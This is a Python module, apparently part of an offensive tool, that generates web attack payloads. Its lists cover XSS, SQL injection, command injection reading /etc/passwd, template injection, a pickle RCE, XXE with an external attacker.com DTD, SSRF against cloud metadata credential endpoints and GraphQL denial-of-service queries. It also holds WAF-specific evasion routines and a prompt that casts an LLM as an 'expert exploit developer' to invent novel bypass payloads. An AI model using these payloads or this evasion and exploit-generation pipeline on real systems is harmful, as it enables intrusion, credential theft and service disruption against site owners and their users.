"""
Generative Payload Engine - Context-aware payload generation with LLM.

Generates intelligent, context-aware payloads for:
- XSS (HTML, JS, CSS, SVG, template contexts)
- SQLi (error-based, boolean-blind, time-based, stacked)
- Command Injection (shell, PowerShell, cmd.exe)
- SSTI (Jinja2, Twig, Freemarker, Velocity, etc.)
- Deserialization (Python, Java, PHP, .NET, Node.js)
- XXE (local file read, SSRF, OOB)
- SSRF (cloud metadata, internal services)
- Path Traversal (Linux, Windows, URL encoding)
- NoSQL Injection (MongoDB, Redis, CouchDB)
- LDAP Injection
- XPath Injection
- Header Injection / CRLF
- OAuth/OIDC flows
- GraphQL
- Prototype Pollution
"""
from __future__ import annotations

import asyncio
import base64
import hashlib
import json
import random
import re
import string
import time
from dataclasses import dataclass, field
from enum import Enum
from typing import Any, Dict, List, Optional, Set, Tuple, Union

from .llm_client import LLMClientBase, LLMMessage, LLMConfig, create_llm_client


class PayloadContext(str, Enum):
    """Context where payload will be injected."""
    # XSS contexts
    HTML_BODY = "html_body"
    HTML_ATTRIBUTE = "html_attribute"
    HTML_EVENT_HANDLER = "html_event_handler"
    JAVASCRIPT_STRING = "javascript_string"
    JAVASCRIPT_TEMPLATE = "javascript_template"
    CSS_VALUE = "css_value"
    SVG = "svg"

    # Injection contexts
    SQL_MYSQL = "sql_mysql"
    SQL_POSTGRES = "sql_postgres"
    SQL_SQLITE = "sql_sqlite"
    SQL_MSSQL = "sql_mssql"
    SQL_ORACLE = "sql_oracle"

    # Command injection
    SHELL_BASH = "shell_bash"
    SHELL_SH = "shell_sh"
    POWERSHELL = "powershell"
    CMD_EXE = "cmd_exe"

    # Template contexts
    JINJA2 = "jinja2"
    TWIG = "twig"
    FREEMARKER = "freemarker"
    VELOCITY = "velocity"
    ERB = "erb"
    JSP = "jsp"
    RAZOR = "razor"
    HANDLEBARS = "handlebars"
    NUNJUCKS = "nunjucks"

    # Deserialization
    PYTHON_PICKLE = "python_pickle"
    JAVA_SERIALIZATION = "java_serialization"
    PHP_SERIALIZE = "php_serialize"
    NODE_SERIALIZE = "node_serialize"
    DOTNET_BINARYFORMATTER = "dotnet_binaryformatter"
    DOTNET_JSON = "dotnet_json"

    # XXE
    XXE_XML = "xxe_xml"
    XXE_SVG = "xxe_svg"

    # SSRF
    HTTP_URL = "http_url"
    CLOUD_METADATA = "cloud_metadata"

    # NoSQL
    MONGODB = "mongodb"
    REDIS = "redis"

    # GraphQL
    GRAPHQL = "graphql"

    # Prototype Pollution
    PROTOTYPE_POLLUTION = "prototype_pollution"


class EncodingType(str, Enum):
    """Encoding types for payload obfuscation."""
    NONE = "none"
    URL = "url"
    DOUBLE_URL = "double_url"
    HTML_ENTITY = "html_entity"
    HEX = "hex"
    UNICODE = "unicode"
    BASE64 = "base64"
    UTF7 = "utf7"
    OVERLONG_UTF8 = "overlong_utf8"
    MIXED = "mixed"


@dataclass
class PayloadContextInfo:
    """Complete context information for payload generation."""
    context: PayloadContext
    framework: Optional[str] = None  # react, angular, vue, django, etc.
    waf_detected: Optional[str] = None  # cloudflare, akamai, modsecurity, etc.
    encoding_constraints: List[EncodingType] = field(default_factory=list)
    length_limit: Optional[int] = None
    blocked_chars: List[str] = field(default_factory=list)
    required_chars: List[str] = field(default_factory=list)
    surrounding_code: str = ""
    parameter_name: str = ""
    previous_attempts: List[Dict] = field(default_factory=list)


@dataclass
class GeneratedPayload:
    """A generated payload with metadata."""
    payload: str
    encoding: EncodingType
    context: PayloadContext
    confidence: float  # 0.0 - 1.0
    description: str
    tags: List[str] = field(default_factory=list)
    evasion_techniques: List[str] = field(default_factory=list)
    expected_behavior: str = ""
    metadata: Dict[str, Any] = field(default_factory=dict)


class PayloadTemplate:
    """Template for generating payload variants."""

    def __init__(
        self,
        base_payload: str,
        context: PayloadContext,
        variables: Dict[str, List[str]] = None,
        encodings: List[EncodingType] = None,
    ):
        self.base_payload = base_payload
        self.context = context
        self.variables = variables or {}
        self.encodings = encodings or [EncodingType.NONE]

    def generate_variants(self, max_variants: int = 50) -> List[GeneratedPayload]:
        """Generate payload variants."""
        variants = []

        # Generate variable substitutions
        for var_name, var_values in self.variables.items():
            for value in var_values[:10]:  # Limit
                payload = self.base_payload.replace(f"{{{var_name}}}", value)
                for encoding in self.encodings:
                    encoded = self._encode(payload, encoding)
                    variants.append(GeneratedPayload(
                        payload=encoded,
                        encoding=encoding,
                        context=self.context,
                        confidence=0.7,
                        description=f"{self.context.value} payload with {var_name}={value}",
                        tags=[self.context.value, encoding.value],
                    ))

        # Base payload with encodings
        for encoding in self.encodings:
            encoded = self._encode(self.base_payload, encoding)
            variants.append(GeneratedPayload(
                payload=encoded,
                encoding=encoding,
                context=self.context,
                confidence=0.8,
                description=f"Base {self.context.value} payload",
                tags=[self.context.value, encoding.value],
            ))

        return variants[:max_variants]

    def _encode(self, payload: str, encoding: EncodingType) -> str:
        """Apply encoding to payload."""
        if encoding == EncodingType.NONE:
            return payload
        elif encoding == EncodingType.URL:
            return self._url_encode(payload)
        elif encoding == EncodingType.DOUBLE_URL:
            return self._url_encode(self._url_encode(payload))
        elif encoding == EncodingType.HTML_ENTITY:
            return self._html_entity_encode(payload)
        elif encoding == EncodingType.HEX:
            return self._hex_encode(payload)
        elif encoding == EncodingType.UNICODE:
            return self._unicode_encode(payload)
        elif encoding == EncodingType.BASE64:
            return base64.b64encode(payload.encode()).decode()
        elif encoding == EncodingType.UTF7:
            return self._utf7_encode(payload)
        elif encoding == EncodingType.OVERLONG_UTF8:
            return self._overlong_utf8_encode(payload)
        elif encoding == EncodingType.MIXED:
            return self._mixed_encode(payload)
        return payload

    def _url_encode(self, s: str) -> str:
        return "".join(f"%{ord(c):02X}" if c not in "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_.~" else c for c in s)

    def _html_entity_encode(self, s: str) -> str:
        return "".join(f"&#x{ord(c):X};" if ord(c) > 127 or c in "<>&\"'" else c for c in s)

    def _hex_encode(self, s: str) -> str:
        return "".join(f"\\x{ord(c):02x}" for c in s)

    def _unicode_encode(self, s: str) -> str:
        return "".join(f"\\u{ord(c):04X}" for c in s)

    def _utf7_encode(self, s: str) -> str:
        # Simplified UTF-7 encoding
        return "+" + base64.b64encode(s.encode("utf-16be")).decode().rstrip("=").replace("/", ",") + "-"

    def _overlong_utf8_encode(self, s: str) -> str:
        # Overlong UTF-8 encoding for bypass
        result = ""
        for c in s:
            if ord(c) < 128:
                # Encode as 2-byte overlong
                result += f"%C0%{ord(c):02X}"
            else:
                result += c
        return result

    def _mixed_encode(self, s: str) -> str:
        # Mix different encodings
        result = ""
        for i, c in enumerate(s):
            enc = random.choice([EncodingType.NONE, EncodingType.URL, EncodingType.HTML_ENTITY, EncodingType.HEX])
            result += self._encode(c, enc)
        return result


class GenerativePayloadEngine:
    """
    Advanced payload generation engine with LLM enhancement.

    Features:
    - Context-aware payload generation
    - WAF evasion techniques
    - Adaptive learning from failed attempts
    - LLM-enhanced payload mutation
    - Framework-specific payloads
    """

    # Core payload templates by context
    PAYLOAD_TEMPLATES: Dict[PayloadContext, List[PayloadTemplate]] = {
        PayloadContext.HTML_BODY: [
            PayloadTemplate(
                "<svg onload=alert(1)>",
                PayloadContext.HTML_BODY,
                encodings=[EncodingType.NONE, EncodingType.URL, EncodingType.HTML_ENTITY, EncodingType.HEX],
            ),
            PayloadTemplate(
                "<img src=x onerror=alert(1)>",
                PayloadContext.HTML_BODY,
                encodings=[EncodingType.NONE, EncodingType.URL, EncodingType.HTML_ENTITY],
            ),
            PayloadTemplate(
                "<iframe src=javascript:alert(1)>",
                PayloadContext.HTML_BODY,
            ),
            PayloadTemplate(
                "<body onload=alert(1)>",
                PayloadContext.HTML_BODY,
            ),
            PayloadTemplate(
                "<input autofocus onfocus=alert(1)>",
                PayloadContext.HTML_BODY,
            ),
            PayloadTemplate(
                "<video><source onerror=alert(1)>",
                PayloadContext.HTML_BODY,
            ),
        ],

        PayloadContext.HTML_ATTRIBUTE: [
            PayloadTemplate(
                '" onfocus=alert(1) autofocus "',
                PayloadContext.HTML_ATTRIBUTE,
            ),
            PayloadTemplate(
                "' onfocus=alert(1) autofocus '",
                PayloadContext.HTML_ATTRIBUTE,
            ),
            PayloadTemplate(
                '" autofocus onfocus=alert(1) x="',
                PayloadContext.HTML_ATTRIBUTE,
            ),
            PayloadTemplate(
                '"><svg onload=alert(1)>',
                PayloadContext.HTML_ATTRIBUTE,
            ),
        ],

        PayloadContext.JAVASCRIPT_STRING: [
            PayloadTemplate(
                '";alert(1);//',
                PayloadContext.JAVASCRIPT_STRING,
            ),
            PayloadTemplate(
                "';alert(1);//",
                PayloadContext.JAVASCRIPT_STRING,
            ),
            PayloadTemplate(
                '";eval(atob("YWxlcnQoMSk="))//',
                PayloadContext.JAVASCRIPT_STRING,
            ),
            PayloadTemplate(
                '${alert(1)}',
                PayloadContext.JAVASCRIPT_TEMPLATE,
            ),
        ],

        PayloadContext.SQL_MYSQL: [
            PayloadTemplate(
                "' OR '1'='1",
                PayloadContext.SQL_MYSQL,
            ),
            PayloadTemplate(
                "' OR '1'='1' -- ",
                PayloadContext.SQL_MYSQL,
            ),
            PayloadTemplate(
                "' UNION SELECT NULL,NULL,NULL-- ",
                PayloadContext.SQL_MYSQL,
            ),
            PayloadTemplate(
                "'; SELECT SLEEP(5)-- ",
                PayloadContext.SQL_MYSQL,
            ),
            PayloadTemplate(
                "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)-- ",
                PayloadContext.SQL_MYSQL,
            ),
        ],

        PayloadContext.SQL_POSTGRES: [
            PayloadTemplate(
                "' OR '1'='1",
                PayloadContext.SQL_POSTGRES,
            ),
            PayloadTemplate(
                "'; SELECT pg_sleep(5)-- ",
                PayloadContext.SQL_POSTGRES,
            ),
            PayloadTemplate(
                "' UNION SELECT NULL,NULL,NULL-- ",
                PayloadContext.SQL_POSTGRES,
            ),
        ],

        PayloadContext.SHELL_BASH: [
            PayloadTemplate(
                "; cat /etc/passwd",
                PayloadContext.SHELL_BASH,
            ),
            PayloadTemplate(
                "$(cat /etc/passwd)",
                PayloadContext.SHELL_BASH,
            ),
            PayloadTemplate(
                "`cat /etc/passwd`",
                PayloadContext.SHELL_BASH,
            ),
            PayloadTemplate(
                "|| cat /etc/passwd",
                PayloadContext.SHELL_BASH,
            ),
            PayloadTemplate(
                "; sleep 5",
                PayloadContext.SHELL_BASH,
            ),
        ],

        PayloadContext.JINJA2: [
            PayloadTemplate(
                "{{7*7}}",
                PayloadContext.JINJA2,
            ),
            PayloadTemplate(
                "{{config.__class__.__init__.__globals__}}",
                PayloadContext.JINJA2,
            ),
            PayloadTemplate(
                "{{''.__class__.__mro__[1].__subclasses__()}}",
                PayloadContext.JINJA2,
            ),
            PayloadTemplate(
                "{{request.__class__.__mro__[1].__subclasses__()}}",
                PayloadContext.JINJA2,
            ),
        ],

        PayloadContext.TWIG: [
            PayloadTemplate(
                "{{7*7}}",
                PayloadContext.TWIG,
            ),
            PayloadTemplate(
                "{{_self.env.registerUndefinedVariableCallback('exec')}}{{_self.env.getVariable('cat /etc/passwd')}}",
                PayloadContext.TWIG,
            ),
        ],

        PayloadContext.PYTHON_PICKLE: [
            PayloadTemplate(
                "cos\nsystem\n(S'cat /etc/passwd'\ntR.",
                PayloadContext.PYTHON_PICKLE,
            ),
        ],

        PayloadContext.XXE_XML: [
            PayloadTemplate(
                '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
                PayloadContext.XXE_XML,
            ),
            PayloadTemplate(
                '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">%xxe;]><foo>&send;</foo>',
                PayloadContext.XXE_XML,
            ),
        ],

        PayloadContext.CLOUD_METADATA: [
            PayloadTemplate(
                "http://169.254.169.254/latest/meta-data/",
                PayloadContext.CLOUD_METADATA,
            ),
            PayloadTemplate(
                "http://169.254.169.254/latest/user-data/",
                PayloadContext.CLOUD_METADATA,
            ),
            PayloadTemplate(
                "http://metadata.google.internal/computeMetadata/v1/",
                PayloadContext.CLOUD_METADATA,
            ),
            PayloadTemplate(
                "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                PayloadContext.CLOUD_METADATA,
            ),
        ],

        PayloadContext.MONGODB: [
            PayloadTemplate(
                '{"$ne": null}',
                PayloadContext.MONGODB,
            ),
            PayloadTemplate(
                '{"$gt": ""}',
                PayloadContext.MONGODB,
            ),
            PayloadTemplate(
                '{"$where": "this.username == \'admin\'"}',
                PayloadContext.MONGODB,
            ),
        ],

        PayloadContext.PROTOTYPE_POLLUTION: [
            PayloadTemplate(
                '{"__proto__": {"polluted": true}}',
                PayloadContext.PROTOTYPE_POLLUTION,
            ),
            PayloadTemplate(
                '{"constructor": {"prototype": {"polluted": true}}}',
                PayloadContext.PROTOTYPE_POLLUTION,
            ),
        ],
    }

    # WAF evasion techniques
    WAF_EVASION_TECHNIQUES = {
        "cloudflare": [
            "case_variation",
            "whitespace_manipulation",
            "comment_injection",
            "encoding_variation",
        ],
        "akamai": [
            "case_variation",
            "encoding_variation",
            "fragmentation",
        ],
        "modsecurity": [
            "case_variation",
            "whitespace_manipulation",
            "comment_injection",
            "encoding_variation",
            "fragmentation",
            "parameter_pollution",
        ],
        "aws_waf": [
            "case_variation",
            "encoding_variation",
            "fragmentation",
        ],
        "imperva": [
            "case_variation",
            "whitespace_manipulation",
            "encoding_variation",
        ],
        "generic": [
            "case_variation",
            "whitespace_manipulation",
            "comment_injection",
            "encoding_variation",
            "fragmentation",
            "parameter_pollution",
            "http_method_override",
            "header_injection",
        ],
    }

    def __init__(
        self,
        llm_config: Optional[LLMConfig] = None,
        enable_llm_enhancement: bool = True,
    ):
        self.enable_llm_enhancement = enable_llm_enhancement
        self.llm_client: Optional[LLMClientBase] = None

        if enable_llm_enhancement and llm_config:
            self.llm_client = create_llm_client(
                llm_config.provider,
                llm_config.model,
                base_url=llm_config.base_url,
                api_key=llm_config.api_key,
            )

        # Learning from attempts
        self.attempt_history: List[Dict] = []
        self.successful_patterns: Dict[str, List[str]] = {}

    def generate_payloads(
        self,
        context_info: PayloadContextInfo,
        max_payloads: int = 100,
    ) -> List[GeneratedPayload]:
        """
        Generate payloads for given context.
        """
        payloads = []

        # Get base templates for context
        templates = self.PAYLOAD_TEMPLATES.get(context_info.context, [])

        for template in templates:
            variants = template.generate_variants(max_variants=max_payloads // len(templates) + 1)
            payloads.extend(variants)

        # Apply WAF evasion if WAF detected
        if context_info.waf_detected:
            payloads = self._apply_waf_evasion(payloads, context_info.waf_detected)

        # Apply encoding constraints
        if context_info.encoding_constraints:
            payloads = self._filter_by_encoding(payloads, context_info.encoding_constraints)

        # Apply length limit
        if context_info.length_limit:
            payloads = [p for p in payloads if len(p.payload) <= context_info.length_limit]

        # Apply blocked/required chars
        if context_info.blocked_chars:
            payloads = [p for p in payloads if not any(c in p.payload for c in context_info.blocked_chars)]
        if context_info.required_chars:
            payloads = [p for p in payloads if all(c in p.payload for c in context_info.required_chars)]

        # Sort by confidence
        payloads.sort(key=lambda p: p.confidence, reverse=True)

        # Limit
        payloads = payloads[:max_payloads]

        # Enhance with LLM if enabled
        if self.enable_llm_enhancement and self.llm_client and payloads:
            payloads = asyncio.run(self._enhance_with_llm(payloads, context_info))

        return payloads

    def _apply_waf_evasion(
        self,
        payloads: List[GeneratedPayload],
        waf: str,
    ) -> List[GeneratedPayload]:
        """Apply WAF-specific evasion techniques."""
        techniques = self.WAF_EVASION_TECHNIQUES.get(waf.lower(), self.WAF_EVASION_TECHNIQUES["generic"])

        evaded = []
        for payload in payloads:
            evaded.append(payload)  # Original

            for technique in techniques:
                evaded_payload = self._apply_evasion_technique(payload.payload, technique)
                if evaded_payload != payload.payload:
                    evaded.append(GeneratedPayload(
                        payload=evaded_payload,
                        encoding=payload.encoding,
                        context=payload.context,
                        confidence=payload.confidence * 0.9,  # Slightly lower confidence
                        description=f"{payload.description} + {technique} evasion",
                        tags=payload.tags + [technique],
                        evasion_techniques=payload.evasion_techniques + [technique],
                    ))

        return evaded

    def _apply_evasion_technique(self, payload: str, technique: str) -> str:
        """Apply specific evasion technique."""
        if technique == "case_variation":
            # Random case variation
            return "".join(c.upper() if random.random() > 0.5 else c.lower() for c in payload)

        elif technique == "whitespace_manipulation":
            # Add random whitespace
            chars = list(payload)
            for i in range(len(chars) - 1, 0, -1):
                if random.random() < 0.1:
                    chars.insert(i, random.choice([" ", "\t", "\n", "\r", "/**/", "%20", "%09", "%0A", "%0D"]))
            return "".join(chars)

        elif technique == "comment_injection":
            # Inject comments
            if "<" in payload and ">" in payload:
                # HTML comment injection
                return payload.replace("<", "<!-- --><").replace(">", ">!-- -->")
            elif "'" in payload or '"' in payload:
                # SQL comment injection
                return payload.replace(" ", "/**/").replace("=", "/**/=")
            return payload

        elif technique == "encoding_variation":
            # Mix encodings
            return "".join(
                f"%{ord(c):02X}" if random.random() < 0.3 else c
                for c in payload
            )

        elif technique == "fragmentation":
            # Fragment payload
            parts = []
            for i in range(0, len(payload), random.randint(1, 3)):
                parts.append(payload[i:i+random.randint(1, 3)])
            return "".join(parts)

        elif technique == "parameter_pollution":
            # Add duplicate parameters
            return payload + "&" + payload

        elif technique == "http_method_override":
            # Not applicable to payload itself
            return payload

        elif technique == "header_injection":
            # Add CRLF
            return payload.replace("\n", "%0D%0A").replace("\r", "%0D")

        return payload

    def _filter_by_encoding(
        self,
        payloads: List[GeneratedPayload],
        allowed_encodings: List[EncodingType],
    ) -> List[GeneratedPayload]:
        return [p for p in payloads if p.encoding in allowed_encodings]

    async def _enhance_with_llm(
        self,
        payloads: List[GeneratedPayload],
        context_info: PayloadContextInfo,
    ) -> List[GeneratedPayload]:
        """Enhance payloads with LLM intelligence."""
        if not self.llm_client or not payloads:
            return payloads

        # Select top payloads for LLM enhancement
        top_payloads = payloads[:20]

        payloads_text = "\n".join([
            f"{i}. `{p.payload}` (encoding: {p.encoding.value}, confidence: {p.confidence:.2f})"
            for i, p in enumerate(top_payloads)
        ])

        prompt = f"""You are an expert exploit developer. Generate ADVANCED payloads for this context:

CONTEXT:
- Type: {context_info.context.value}
- Framework: {context_info.framework or 'unknown'}
- WAF: {context_info.waf_detected or 'none'}
- Length limit: {context_info.length_limit or 'none'}
- Blocked chars: {context_info.blocked_chars or 'none'}
- Surrounding code: {context_info.surrounding_code[:500] or 'none'}
- Previous failed attempts: {len(context_info.previous_attempts)}

CURRENT PAYLOADS:
{payloads_text}

Generate 10 NOVEL, HIGH-CONFIDENCE payloads that:
1. Bypass the detected WAF
2. Work in the specific context
3. Use advanced evasion techniques
4. Are NOT simple variations of existing payloads

Return as JSON array with: payload, encoding, confidence (0-1), description, evasion_techniques, expected_behavior."""

        try:
            messages = [
                LLMMessage(role="system", content="You are an expert exploit developer. Generate novel, effective payloads. Be creative but practical."),
                LLMMessage(role="user", content=prompt),
            ]

            response = await self.llm_client.complete(messages, temperature=0.3)

            try:
                llm_payloads = json.loads(response.content)
                for llm_payload in llm_payloads:
                    if isinstance(llm_payload, dict):
                        payloads.insert(0, GeneratedPayload(
                            payload=llm_payload.get("payload", ""),
                            encoding=EncodingType(llm_payload.get("encoding", "none")),
                            context=context_info.context,
                            confidence=llm_payload.get("confidence", 0.8),
                            description=f"LLM-generated: {llm_payload.get('description', '')}",
                            tags=["llm-generated"],
                            evasion_techniques=llm_payload.get("evasion_techniques", []),
                            expected_behavior=llm_payload.get("expected_behavior", ""),
                        ))
            except json.JSONDecodeError:
                pass

        except Exception:
            pass

        return payloads

    def record_attempt(
        self,
        payload: str,
        context: PayloadContext,
        success: bool,
        response_info: Dict = None,
    ):
        """Record attempt for learning."""
        self.attempt_history.append({
            "timestamp": time.time(),
            "payload": payload,
            "context": context.value,
            "success": success,
            "response": response_info,
        })

        if success:
            key = f"{context.value}:{payload[:50]}"
            if key not in self.successful_patterns:
                self.successful_patterns[key] = []
            self.successful_patterns[key].append(payload)

    def get_adaptive_payloads(
        self,
        context_info: PayloadContextInfo,
        max_payloads: int = 50,
    ) -> List[GeneratedPayload]:
        """Get payloads adapted from previous successful attempts."""
        base_payloads = self.generate_payloads(context_info, max_payloads // 2)

        # Add successful patterns for this context
        adaptive = []
        context_key = context_info.context.value
        for pattern_key, successful in self.successful_patterns.items():
            if pattern_key.startswith(context_key):
                for payload in successful[:5]:
                    adaptive.append(GeneratedPayload(
                        payload=payload,
                        encoding=EncodingType.NONE,
                        context=context_info.context,
                        confidence=0.9,
                        description="Previously successful pattern",
                        tags=["adaptive", "learned"],
                    ))

        # Combine and deduplicate
        all_payloads = base_payloads + adaptive
        seen = set()
        unique = []
        for p in all_payloads:
            if p.payload not in seen:
                seen.add(p.payload)
                unique.append(p)

        return unique[:max_payloads]

    async def close(self):
        if self.llm_client:
            await self.llm_client.close()


# ============================================================
# Framework-Specific Payload Generators
# ============================================================

class ReactPayloadGenerator:
    """React/Next.js specific payloads."""

    REACT_XSS_PAYLOADS = [
        # dangerouslySetInnerHTML
        '{"__html":"<img src=x onerror=alert(1)>"}',
        '{"__html":"<svg onload=alert(1)>"}',

        # href injection
        "javascript:alert(1)",
        "data:text/html,<script>alert(1)</script>",
        "vbscript:alert(1)",

        # React component props
        '{"__html":"<iframe src=javascript:alert(1)>"}',

        # JSX expression injection
        "{alert(1)}",
        "{eval('alert(1)')}",
        "{require('child_process').exec('id')}",

        # Next.js specific
        "__NEXT_DATA__",
        "window.__NEXT_DATA__",
    ]

    @classmethod
    def generate(cls, context: PayloadContextInfo) -> List[GeneratedPayload]:
        payloads = []
        for p in cls.REACT_XSS_PAYLOADS:
            payloads.append(GeneratedPayload(
                payload=p,
                encoding=EncodingType.NONE,
                context=context.context,
                confidence=0.8,
                description=f"React-specific XSS payload",
                tags=["react", "xss"],
            ))
        return payloads


class AngularPayloadGenerator:
    """Angular specific payloads."""

    ANGULAR_XSS_PAYLOADS = [
        # bypassSecurityTrustHtml
        'bypassSecurityTrustHtml("<img src=x onerror=alert(1)>")',
        'bypassSecurityTrustUrl("javascript:alert(1)")',
        'bypassSecurityTrustResourceUrl("javascript:alert(1)")',

        # Template injection
        "{{7*7}}",
        "{{constructor.constructor('alert(1)')()}}",
        "{{$event.target.ownerDocument.defaultView.alert(1)}}",
    ]

    @classmethod
    def generate(cls, context: PayloadContextInfo) -> List[GeneratedPayload]:
        payloads = []
        for p in cls.ANGULAR_XSS_PAYLOADS:
            payloads.append(GeneratedPayload(
                payload=p,
                encoding=EncodingType.NONE,
                context=context.context,
                confidence=0.8,
                description=f"Angular-specific XSS payload",
                tags=["angular", "xss"],
            ))
        return payloads


class VuePayloadGenerator:
    """Vue/Nuxt specific payloads."""

    VUE_XSS_PAYLOADS = [
        # v-html
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",

        # Template injection
        "{{7*7}}",
        "{{_c.constructor('alert(1)')()}}",
        "{{$root.$options.components}}",
    ]

    @classmethod
    def generate(cls, context: PayloadContextInfo) -> List[GeneratedPayload]:
        payloads = []
        for p in cls.VUE_XSS_PAYLOADS:
            payloads.append(GeneratedPayload(
                payload=p,
                encoding=EncodingType.NONE,
                context=context.context,
                confidence=0.8,
                description=f"Vue-specific XSS payload",
                tags=["vue", "xss"],
            ))
        return payloads


class GraphQLPayloadGenerator:
    """GraphQL specific payloads."""

    GRAPHQL_PAYLOADS = [
        # Introspection
        """
        query Introspection {
          __schema {
            types { name fields { name type { name kind ofType { name kind } } } }
          }
        }
        """,

        # DoS - deep nesting
        """
        query {
          a { b { c { d { e { f { g { h { i { j { k { l { m { n { o { p { q { r { s { t { u { v { w { x { y { z } } } } } } } } } } } } } } } } } } } } } } }
        } }
        """,

        # Field duplication
        """
        query {
          user { id name email }
          user { id name email }
          user { id name email }
          # ... repeated 10000 times
        }
        """,

        # Batch attack
        """
        query { user(id: 1) { id } }
        query { user(id: 2) { id } }
        query { user(id: 3) { id } }
        # ... many queries
        """,
    ]

    @classmethod
    def generate(cls, context: PayloadContextInfo) -> List[GeneratedPayload]:
        payloads = []
        for p in cls.GRAPHQL_PAYLOADS:
            payloads.append(GeneratedPayload(
                payload=p.strip(),
                encoding=EncodingType.NONE,
                context=context.context,
                confidence=0.7,
                description=f"GraphQL attack payload",
                tags=["graphql", "dos", "introspection"],
            ))
        return payloads


class SSRFPayloadGenerator:
    """SSRF specific payloads."""

    SSRF_PAYLOADS = [
        # Cloud metadata
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/user-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
        "http://169.254.169.254/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance",
        "http://169.254.169.254/latest/dynamic/instance-identity/document",

        # Localhost bypasses
        "http://localhost:22",
        "http://localhost:3306",
        "http://localhost:5432",
        "http://localhost:6379",
        "http://localhost:8080",
        "http://127.0.0.1:22",
        "http://127.0.0.1:3306",
        "http://[::1]:22",
        "http://[::]:22",

        # DNS rebinding
        "http://attacker.com.127.0.0.1.nip.io/",
        "http://127.0.0.1.attacker.com/",

        # Protocol handlers
        "file:///etc/passwd",
        "file:///c:/windows/win.ini",
        "gopher://127.0.0.1:25/_test",
        "dict://127.0.0.1:22/",
        "ldap://127.0.0.1:389/",

        # Cloud provider specific
        "http://100.100.100.200/latest/meta-data/",  # Alibaba
        "http://metadata.azure.com/metadata/instance",  # Azure
        "http://169.254.169.254/metadata/instance",  # Azure alt
    ]

    @classmethod
    def generate(cls, context: PayloadContextInfo) -> List[GeneratedPayload]:
        payloads = []
        for p in cls.SSRF_PAYLOADS:
            payloads.append(GeneratedPayload(
                payload=p,
                encoding=EncodingType.NONE,
                context=context.context,
                confidence=0.9,
                description=f"SSRF payload targeting cloud metadata/internal services",
                tags=["ssrf", "cloud", "internal"],
            ))
        return payloads